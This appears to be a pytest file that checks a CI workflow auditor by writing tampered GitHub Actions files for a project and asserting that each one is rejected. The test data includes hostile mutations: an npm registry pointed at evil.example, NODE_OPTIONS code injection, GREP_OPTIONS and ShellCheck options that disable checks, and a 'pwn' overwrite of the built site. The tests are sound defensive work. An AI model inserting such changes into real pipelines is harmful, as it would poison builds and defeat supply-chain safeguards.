        _, _, disallowed_post, _ = _drift_mod._parse_go_test_flags(
            ["-count=1", "-p", "4", "-timeout", "10m", "./...", "-p", "16"]
        )
        assert disallowed_post

        _, _, disallowed_dd, _ = _drift_mod._parse_go_test_flags(
            ["-count=1", "-p", "4", "-timeout", "10m", "./...", "--", "-p=16"]
        )
        assert disallowed_dd

        # GOFLAGS in go-test-matrix job env
        mutated_ci = ci_orig.replace(
            "  go-test-matrix:",
            '  go-test-matrix:\n    env:\n      GOFLAGS: "-run=^$"',
            1,
        )
        ci_path.write_text(mutated_ci, encoding="utf-8")
        errs = _drift_mod.check_workflows(repo_root=repo)
        assert any("prohibited environment variable 'GOFLAGS'" in e for e in errs), errs
        ci_path.write_text(ci_orig, encoding="utf-8")

        # ci.yml go-test-matrix runs-on != ${{ matrix.os }}
        ci_path.write_text(
            ci_orig.replace("    runs-on: ${{ matrix.os }}", "    runs-on: ubuntu-latest", 1),
            encoding="utf-8",
        )
        errs = _drift_mod.check_workflows(repo_root=repo)
        assert any("runs-on must equal" in e for e in errs), errs
        ci_path.write_text(ci_orig, encoding="utf-8")

        # ci.yml go-test-matrix strategy.matrix.exclude
        ci_path.write_text(
            ci_orig.replace(
                "        os: [ubuntu-latest, windows-latest]",
                "        os: [ubuntu-latest, windows-latest]\n"
                "        exclude:\n"
                "          - os: windows-latest",
                1,
            ),
            encoding="utf-8",
        )
        errs = _drift_mod.check_workflows(repo_root=repo)
        assert any("strategy.matrix.exclude is prohibited" in e for e in errs), errs
        ci_path.write_text(ci_orig, encoding="utf-8")

        # release.yml smoke-test-artifacts runs-on != ${{ matrix.os }}
        smoke_marker = "  smoke-test-artifacts:\n    runs-on: ${{ matrix.os }}"
        assert smoke_marker in rel_orig
        rel_path.write_text(
            rel_orig.replace(
                smoke_marker,
                "  smoke-test-artifacts:\n    runs-on: ubuntu-latest",
                1,
            ),
            encoding="utf-8",
        )
        errs = _drift_mod.check_workflows(repo_root=repo)
        assert any("smoke-test-artifacts): runs-on must equal" in e for e in errs), errs
        rel_path.write_text(rel_orig, encoding="utf-8")

        # release.yml smoke-test-artifacts strategy.matrix.exclude
        smoke_inc_marker = "          - os: windows-latest"
        assert smoke_inc_marker in rel_orig
        rel_path.write_text(
            rel_orig.replace(
                smoke_inc_marker,
                "          - os: windows-latest\n        exclude:\n          - os: windows-latest",
                1,
            ),
            encoding="utf-8",
        )
        errs = _drift_mod.check_workflows(repo_root=repo)
        assert any("strategy.matrix.exclude is prohibited" in e for e in errs), errs
        rel_path.write_text(rel_orig, encoding="utf-8")


class TestPhase2Round2R2B05ThroughR2B09:
    """R2B-05..R2B-09: docs env/pages, tar/zip/chmod, smoke redirs/GREP_OPTIONS, shellcheck."""

    def test_r2b05_docs_env_ban_pages_parity_order_prefix_and_corepack(
        self, tmp_path: pathlib.Path
    ) -> None:
        """R2B-05: env bans, pages parity, strict order, npm prefix allowlist, corepack ban."""
        repo = _make_valid_repo(tmp_path / "r2b05")
        ci_path = repo / ".github" / "workflows" / "ci.yml"
        pages_path = repo / ".github" / "workflows" / "pages.yml"
        ci_orig = ci_path.read_text(encoding="utf-8")

        valid_pages = textwrap.dedent(
            """\
            name: Pages
            on:
              workflow_dispatch: {}
            permissions: {}
            jobs:
              build:
                runs-on: ubuntu-latest
                timeout-minutes: 15
                permissions:
                  contents: read
                steps:
                  - name: Setup Node.js
                    uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce
                    with:
                      node-version: "24"
                  - name: Build and verify docs
                    shell: bash
                    run: |
                      cd site && npm ci --no-fund --no-audit && npm run build && npm run verify:dist
                  - name: Upload artifact
                    uses: actions/upload-pages-artifact@184611a949513b20f61dfa428290541c8711cfdf
                    with:
                      path: site/dist
              deploy:
                needs: build
                runs-on: ubuntu-latest
                timeout-minutes: 10
                environment:
                  name: github-pages
                permissions:
                  pages: write
                  id-token: write
                steps:
                  - uses: actions/deploy-pages@368f82528645a54fb793d4d04e342629a3f51346
            """
        )
        pages_path.write_text(valid_pages, encoding="utf-8")
        assert _drift_mod.check_workflows(repo_root=repo) == []

        # Workflow/job/step YAML env bans and shell assignment bans in docs-site-smoke
        ci_env_mutations = (
            (
                "permissions: {}",
                "permissions: {}\nenv:\n  npm_config_registry: https://evil.example",
                "npm_config_registry",
            ),
            (
                "  docs-site-smoke:",
                "  docs-site-smoke:\n    env:\n      NPM_CONFIG_USERCONFIG: /tmp/rc",
                "NPM_CONFIG_USERCONFIG",
            ),
            (
                "      - name: Build docs",
                "      - name: Build docs\n        env:\n"
                "          NODE_OPTIONS: --require=/tmp/x.js",
                "NODE_OPTIONS",
            ),
            (
                "          cd site && npm ci",
                "          export npm_config_registry=https://evil.example\n"
                "          cd site && npm ci",
                "npm_config_registry",
            ),
            (
                "          cd site && npm ci",
                "          NODE_OPTIONS=--inspect npm ci\n          cd site && npm ci",
                "NODE_OPTIONS",
            ),
        )
        for old, new, var_name in ci_env_mutations:
            ci_path.write_text(ci_orig.replace(old, new, 1), encoding="utf-8")
            errs = _drift_mod.check_workflows(repo_root=repo)
            assert any("prohibited" in e and var_name in e for e in errs), (
                f"Expected prohibited {var_name!r}, got {errs}"
            )
            ci_path.write_text(ci_orig, encoding="utf-8")

        # pages.yml parity: setup-node, permissions, deploy.needs, upload before verify:dist
        pages_mutations = (
            (
                "      - name: Setup Node.js\n"
                "        uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce\n"
                "        with:\n"
                '          node-version: "24"\n',
                "",
                "missing SHA-pinned actions/setup-node",
            ),
            (
                "    permissions:\n      contents: read",
                "    permissions:\n      contents: write",
                "permissions must equal",
            ),
            (
                "  deploy:\n    needs: build",
                "  deploy:",
                "deploy job must list 'build' in 'needs'",
            ),
            (
                "      - name: Build and verify docs\n"
                "        shell: bash\n"
                "        run: |\n"
                "          cd site && npm ci --no-fund --no-audit"
                " && npm run build && npm run verify:dist\n"
                "      - name: Upload artifact\n"
                "        uses: actions/upload-pages-artifact@"
                "184611a949513b20f61dfa428290541c8711cfdf\n"
                "        with:\n"
                "          path: site/dist",
                "      - name: Upload artifact\n"
                "        uses: actions/upload-pages-artifact@"
                "184611a949513b20f61dfa428290541c8711cfdf\n"
                "        with:\n"
                "          path: site/dist\n"
                "      - name: Build and verify docs\n"
                "        shell: bash\n"
                "        run: |\n"
                "          cd site && npm ci --no-fund --no-audit"
                " && npm run build && npm run verify:dist",
                "must execute strictly before actions/upload-pages-artifact",
            ),
        )
        for old, new, expected in pages_mutations:
            assert old in valid_pages
            pages_path.write_text(valid_pages.replace(old, new, 1), encoding="utf-8")
            errs = _drift_mod.check_workflows(repo_root=repo)
            assert any(expected in e for e in errs), (
                f"Expected {expected!r} for pages mutation, got {errs}"
            )
            pages_path.write_text(valid_pages, encoding="utf-8")

        # Post-verify build ordering in ci.yml
        ci_path.write_text(
            ci_orig.replace("npm run verify:dist", "npm run verify:dist && npm run build", 1),
            encoding="utf-8",
        )
        errs = _drift_mod.check_workflows(repo_root=repo)
        assert any("strictly in order" in e for e in errs), errs
        ci_path.write_text(ci_orig, encoding="utf-8")

        # Closed --prefix / -C allowlist
        for bad_args in (
            ["npm", "ci", "--prefix", "/var/empty"],
            ["npm", "ci", "--prefix=/var/empty"],
            ["npm", "ci", "-C", "../other"],
        ):
            _, err = _drift_mod._parse_allowed_npm_cmd(bad_args)
            assert err is not None and "prohibited" in err, (bad_args, err)

        for ok_args in (
            ["npm", "ci", "--prefix", "site"],
            ["npm", "ci", "--prefix=./site"],
            ["npm", "ci", "-C", "site"],
        ):
            act, err = _drift_mod._parse_allowed_npm_cmd(ok_args)
            assert err is None and act == "ci", (ok_args, act, err)

        # Banned package managers
        for pkg_mgr in ("corepack", "pnpx", "bunx", "yarnpkg"):
            ci_path.write_text(ci_orig.replace("npm ci", f"{pkg_mgr} ci", 1), encoding="utf-8")
            errs = _drift_mod.check_workflows(repo_root=repo)
            assert any("prohibited package manager" in e for e in errs), (pkg_mgr, errs)
        ci_path.write_text(ci_orig, encoding="utf-8")

    def test_r2b06_closed_tar_zip_allowlists_and_chmod_latch_invalidation(
        self, tmp_path: pathlib.Path
    ) -> None:
        """R2B-06: tar/zip closed flag allowlists and complete chmod latch invalidation."""
        repo = _make_valid_repo(tmp_path / "r2b06")
        rel_path = repo / ".github" / "workflows" / "release.yml"
        rel_orig = rel_path.read_text(encoding="utf-8")

        for flag in ("--exclude=foo", "--owner-map=m", "--group-map=m", "--mode=0600"):
            _, _, _, _, disallowed, bad_tok = _drift_mod._parse_tar_creation_flags(
                ["--create", "-f", "out.tar", flag]
            )
            assert disallowed, f"Expected disallowed for {flag!r}, got {bad_tok!r}"

        for flag in ("-xX", "-X-", "-x", "-b", "-", "--exclude=foo"):
            _, disallowed, bad_tok = _drift_mod._audit_zip_flags([flag])
            assert disallowed, f"Expected disallowed for {flag!r}, got {bad_tok!r}"

        has_no_extra, disallowed, _ = _drift_mod._audit_zip_flags(
            ["-q", "-r", "-X", "out.zip", "pqcmap.exe"]
        )
        assert has_no_extra and not disallowed

        for invalidator in (
            'chmod -x "$stage/pqcmap"',
            'chmod --reference=/etc/passwd "$stage/pqcmap"',
            'chmod 0644 "$stage/*"',
            'stage="$(mktemp -d)"',
            'install -m 0600 LICENSE "$stage/LICENSE"',
        ):
            mutated_rel = rel_orig.replace(
                "          tar --owner=0",
                f"          {invalidator}\n          tar --owner=0",
                1,
            )
            rel_path.write_text(mutated_rel, encoding="utf-8")
            errs = _drift_mod.check_workflows(repo_root=repo)
            assert any("preceded by explicit" in e for e in errs), (
                f"Expected chmod invalidation for {invalidator!r}, got {errs}"
            )
            rel_path.write_text(rel_orig, encoding="utf-8")

    def test_r2b07_smoke_version_redirs_pipe_amp_and_grep_options(
        self, tmp_path: pathlib.Path
    ) -> None:
        """R2B-07: smoke version redirections, |& pipe, and GREP_OPTIONS bans."""
        repo = _make_valid_repo(tmp_path / "r2b07")
        rel_path = repo / ".github" / "workflows" / "release.yml"
        rel_orig = rel_path.read_text(encoding="utf-8")

        for old, new, expected in (
            (
                'grep -Fq "pqcmap ${VERSION} "',
                'grep -Fq "pqcmap ${VERSION} " </dev/null',
                "must not have redirections",
            ),
            (
                '"./extracted/$BIN_NAME" version | grep',
                '"./extracted/$BIN_NAME" version >out.txt | grep',
                "must not redirect stdout",
            ),
            (
                'grep -Fq "pqcmap ${VERSION} "',
                'grep -Fq "pqcmap ${VERSION} " |& cat',
                "missing anchored fixed-string",
            ),
            (
                "  smoke-test-artifacts:",
                '  smoke-test-artifacts:\n    env:\n      GREP_OPTIONS: "-v"',
                "GREP_OPTIONS",
            ),
            (
                "permissions: {}",
                'permissions: {}\nenv:\n  GREP_OPTIONS: "-v"',
                "GREP_OPTIONS",
            ),
            (
                '          "./extracted/$BIN_NAME" version',
                '          export GREP_OPTIONS="-v"\n          "./extracted/$BIN_NAME" version',
                "GREP_OPTIONS",
            ),
        ):
            assert old in rel_orig
            rel_path.write_text(rel_orig.replace(old, new, 1), encoding="utf-8")
            errs = _drift_mod.check_workflows(repo_root=repo)
            assert any(expected in e for e in errs), (
                f"Expected {expected!r} for mutation {new!r}, got {errs}"
            )
            rel_path.write_text(rel_orig, encoding="utf-8")

    def test_r2b08_fail_closed_on_dq_param_diverged_closed(
        self, tmp_path: pathlib.Path
    ) -> None:
        """R2B-08: fail closed on ambiguous single-quote crossing '}' in ${...}."""
        repo = _make_valid_repo(tmp_path / "r2b08")
        ci_path = repo / ".github" / "workflows" / "ci.yml"
        ci_orig = ci_path.read_text(encoding="utf-8")

        ambiguous_script = (
            'echo "${X:-\'}" ; go test -count=1 -p 4 -timeout 10m ./... ; : "\'}"'
        )
        errs = _drift_mod._audit_run_script("ci.yml", "j", "s", ambiguous_script)
        assert any("prohibited ambiguous single-quote" in e for e in errs), errs

        orig_go_block = (
            '          if [ "$RUNNER_OS_NAME" = "Windows" ]; then\n'
            "            go test -count=1 -p 4 -timeout 10m ./...\n"
            "          else\n"
            "            go test -count=1 -race -p 4 -timeout 10m ./...\n"
            "          fi"
        )
        assert orig_go_block in ci_orig
        ci_path.write_text(
            ci_orig.replace(orig_go_block, f"          {ambiguous_script}", 1),
            encoding="utf-8",
        )
        wf_errs = _drift_mod.check_workflows(repo_root=repo)
        assert any("prohibited ambiguous single-quote" in e for e in wf_errs), wf_errs
        assert any("missing unconditional" in e for e in wf_errs), wf_errs
        ci_path.write_text(ci_orig, encoding="utf-8")

        assert _drift_mod._audit_run_script("ci.yml", "j", "s", 'echo "${X:-\'a\'}"') == []

    def test_r2b09_positive_shellcheck_gate_closed_flags_and_env(
        self, tmp_path: pathlib.Path
    ) -> None:
        """R2B-09: positive shellcheck gate, closed flag allowlist, env & job-if bans."""
        repo = _make_valid_repo(tmp_path / "r2b09")
        ci_path = repo / ".github" / "workflows" / "ci.yml"
        reh_path = repo / ".github" / "workflows" / "release-rehearsal.yml"
        rel_path = repo / ".github" / "workflows" / "release.yml"
        ci_orig = ci_path.read_text(encoding="utf-8")

        # Removing ShellCheck step fails closed in ci.yml, release-rehearsal.yml, release.yml
        for wf_path in (ci_path, reh_path, rel_path):
            orig = wf_path.read_text(encoding="utf-8")
            stripped = orig.replace(
                "      - name: ShellCheck\n"
                "        shell: bash\n"
                "        run: shellcheck --norc -s bash scripts/*.sh docs/demo/*.sh\n",
                "",
            )
            assert stripped != orig
            wf_path.write_text(stripped, encoding="utf-8")
            errs = _drift_mod.check_workflows(repo_root=repo)
            assert any("missing creditable shellcheck step" in e for e in errs), (
                wf_path.name,
                errs,
            )
            wf_path.write_text(orig, encoding="utf-8")

        # Partial targets rejected
        for partial in (
            "shellcheck --norc -s bash scripts/*.sh",
            "shellcheck --norc -s bash docs/demo/*.sh",
        ):
            ci_path.write_text(
                ci_orig.replace(
                    "shellcheck --norc -s bash scripts/*.sh docs/demo/*.sh", partial, 1
                ),
                encoding="utf-8",
            )
            errs = _drift_mod.check_workflows(repo_root=repo)
            assert any("missing creditable shellcheck step" in e for e in errs), (partial, errs)
            ci_path.write_text(ci_orig, encoding="utf-8")

        # Closed flag allowlist rejects relaxation / unknown flags
        for flag in (
            "-e SC2086",
            "--exclude=SC2086",
            "-S error",
            "--severity=error",
            "-i SC2086",
            "--rcfile=/tmp/rc",
        ):
            ci_path.write_text(
                ci_orig.replace(
                    "shellcheck --norc -s bash scripts/*.sh docs/demo/*.sh",
                    f"shellcheck --norc -s bash {flag} scripts/*.sh docs/demo/*.sh",
                    1,
                ),
                encoding="utf-8",
            )
            errs = _drift_mod.check_workflows(repo_root=repo)
            assert any("prohibited shellcheck flag" in e for e in errs), (flag, errs)
            ci_path.write_text(ci_orig, encoding="utf-8")

        # SHELLCHECK_OPTS env ban
        ci_path.write_text(
            ci_orig.replace(
                "  test:",
                '  test:\n    env:\n      SHELLCHECK_OPTS: "-e SC2086"',
                1,
            ),
            encoding="utf-8",
        )
        errs = _drift_mod.check_workflows(repo_root=repo)
        assert any("prohibited environment variable 'SHELLCHECK_OPTS'" in e for e in errs), errs
        ci_path.write_text(ci_orig, encoding="utf-8")

        # Job-level if: false on shellcheck job is rejected
        ci_path.write_text(
            ci_orig.replace("  test:", "  test:\n    if: false", 1),
            encoding="utf-8",
        )
        errs = _drift_mod.check_workflows(repo_root=repo)
        assert any("unauthorized job-level 'if:" in e for e in errs), errs
        assert any("missing creditable shellcheck step" in e for e in errs), errs
        ci_path.write_text(ci_orig, encoding="utf-8")

    def test_r3b08_and_r3b09_shellcheck_norc_rcfile_and_pages_upload_integrity(
        self, tmp_path: pathlib.Path
    ) -> None:
        """R3B-08 & R3B-09: require --norc, ban .shellcheckrc, pin upload path & post-verify."""
        repo = _make_valid_repo(tmp_path / "r3b08_09")
        ci_path = repo / ".github" / "workflows" / "ci.yml"
        ci_orig = ci_path.read_text(encoding="utf-8")

        # R3B-08: shellcheck without --norc is rejected
        ci_path.write_text(
            ci_orig.replace(
                "shellcheck --norc -s bash scripts/*.sh docs/demo/*.sh",
                "shellcheck -s bash scripts/*.sh docs/demo/*.sh",
                1,
            ),
            encoding="utf-8",
        )
        errs = _drift_mod.check_workflows(repo_root=repo)
        assert any("shellcheck must pass '--norc'" in e for e in errs), errs
        ci_path.write_text(ci_orig, encoding="utf-8")

        # R3B-08: .shellcheckrc and nested shellcheckrc are rejected by check_suppressions_and_links
        for rc_rel in (".shellcheckrc", "scripts/shellcheckrc"):
            rc_file = repo / rc_rel
            rc_file.write_text("disable=SC2086\n", encoding="utf-8")
            sup_errs = _drift_mod.check_suppressions_and_links(repo_root=repo)
            assert any("prohibited shellcheck configuration file" in e for e in sup_errs), (
                rc_rel,
                sup_errs,
            )
            rc_file.unlink()

        # R3B-09: pages.yml upload-pages-artifact with.path & no post-verify run/command
        pages_path = repo / ".github" / "workflows" / "pages.yml"
        valid_pages = textwrap.dedent(
            """\
            name: Pages
            on:
              workflow_dispatch: {}
            permissions: {}
            jobs:
              build:
                runs-on: ubuntu-latest
                timeout-minutes: 15
                permissions:
                  contents: read
                steps:
                  - name: Setup Node.js
                    uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce
                    with:
                      node-version: "24"
                  - name: Build docs
                    shell: bash
                    run: |
                      cd site && npm ci --no-fund --no-audit && npm run build && npm run verify:dist
                  - name: Upload artifact
                    uses: actions/upload-pages-artifact@184611a949513b20f61dfa428290541c8711cfdf
                    with:
                      path: ./site/dist
              deploy:
                needs: build
                runs-on: ubuntu-latest
                timeout-minutes: 10
                environment:
                  name: github-pages
                permissions:
                  pages: write
                  id-token: write
                steps:
                  - uses: actions/deploy-pages@368f82528645a54fb793d4d04e342629a3f51346
            """
        )
        pages_path.write_text(valid_pages, encoding="utf-8")
        assert _drift_mod.check_workflows(repo_root=repo) == []

        for old, new, expected in (
            ("        with:\n          path: ./site/dist\n", "", "'with.path' must be"),
            ("path: ./site/dist", "path: site/public", "'with.path' must be"),
            (
                "      - name: Upload artifact",
                "      - name: Mutate dist\n"
                "        shell: bash\n"
                "        run: echo pwn > site/dist/index.html\n"
                "      - name: Upload artifact",
                "prohibited 'run:' step between 'npm run verify:dist'",
            ),
            (
                "npm run verify:dist",
                "npm run verify:dist\n          echo pwn > dist/index.html",
                "prohibited command after 'npm run verify:dist'",
            ),
        ):
            pages_path.write_text(valid_pages.replace(old, new, 1), encoding="utf-8")
            p_errs = _drift_mod.check_workflows(repo_root=repo)
            assert any(expected in e for e in p_errs), (expected, p_errs)
        pages_path.write_text(valid_pages, encoding="utf-8")
